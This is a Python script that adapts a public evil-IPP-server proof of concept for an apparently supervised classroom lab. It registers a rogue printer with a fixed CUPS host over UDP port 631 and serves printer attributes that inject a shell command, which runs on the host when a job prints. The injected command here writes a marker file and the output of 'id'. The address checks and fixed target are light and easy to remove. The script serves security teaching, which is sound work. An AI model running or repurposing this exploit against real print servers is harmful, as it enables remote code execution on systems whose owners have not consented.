#!/usr/bin/env python3
"""Fixed-target classroom adaptation of Vulhub's pinned evil IPP example."""
import argparse
import importlib.util
import ipaddress
from pathlib import Path
import re
import socket
import sys
import threading
import logging

UPSTREAM_COMMIT = '685b5206148b182301a90b7d2363a97a2690ef71'


def main():
    p = argparse.ArgumentParser(description=__doc__)
    p.add_argument('--upstream', type=Path, required=True, help='Pinned evil-ipp-server checkout')
    p.add_argument('--vpn-ip', required=True, help='Your own assigned 10.8.0.x VPN address')
    p.add_argument('--token', required=True, help='Fresh TA-issued token, 3–40 letters/digits/underscores/hyphens')
    a = p.parse_args()
    if not re.fullmatch(r'[A-Za-z0-9][A-Za-z0-9_-]{2,39}', a.token):
        p.error('Invalid token')
    addr = ipaddress.ip_address(a.vpn_ip)
    if addr not in ipaddress.ip_network('10.8.0.0/24') or not (20 <= int(str(addr).split('.')[-1]) <= 25 or 50 <= int(str(addr).split('.')[-1]) <= 89):
        p.error('Use your own assigned student or instructor VPN address')
    sys.path.insert(0, str(a.upstream.resolve()))
    spec = importlib.util.spec_from_file_location('cpeg_upstream_ipp', a.upstream / 'poc.py')
    mod = importlib.util.module_from_spec(spec)
    spec.loader.exec_module(mod)
    from ippserver.constants import SectionEnum, TagEnum
    logging.basicConfig(level=logging.DEBUG, format='%(asctime)s %(message)s')
    uri = f'http://{a.vpn_ip}:8000/printers/cpeg-{a.token}'
    marker = f'/tmp/cpeg-{a.token}.txt'
    # A fresh small marker and id output are the entire server-side proof.
    command = f'printf CPEG_{a.token} > {marker}; id >> {marker}'
    class ClassroomPrinter(mod.MaliciousPrinter):
        def printer_list_attributes(self):
            attrs = super().printer_list_attributes()
            attrs[(SectionEnum.printer, b'printer-uri-supported', TagEnum.uri)] = [uri.encode()]
            attrs[(SectionEnum.printer, b'printer-name', TagEnum.name_without_language)] = [f'cpeg-{a.token}'.encode()]
            attrs[(SectionEnum.printer, b'printer-info', TagEnum.text_without_language)] = [f'CPEG {a.token}'.encode()]
            return attrs
    server = mod.IPPServer((a.vpn_ip, 8000), mod.IPPRequestHandler, ClassroomPrinter(command))
    worker = threading.Thread(target=server.serve_forever, daemon=True)
    worker.start()
    message = f'0 3 {uri} "CPEG lab" "cpeg-{a.token}"'.encode()
    with socket.socket(socket.AF_INET, socket.SOCK_DGRAM) as sock:
        sock.sendto(message, ('10.8.1.14', 631))
    print('Sent one discovery packet to 10.8.1.14:631/UDP. IPP listener:', uri, flush=True)
    print('Schedule one test print for your queue. TA verifies:', marker, flush=True)
    try:
        while worker.is_alive(): worker.join(1)
    except KeyboardInterrupt:
        pass
    finally:
        server.shutdown()
        server.server_close()


if __name__ == '__main__':
    main()
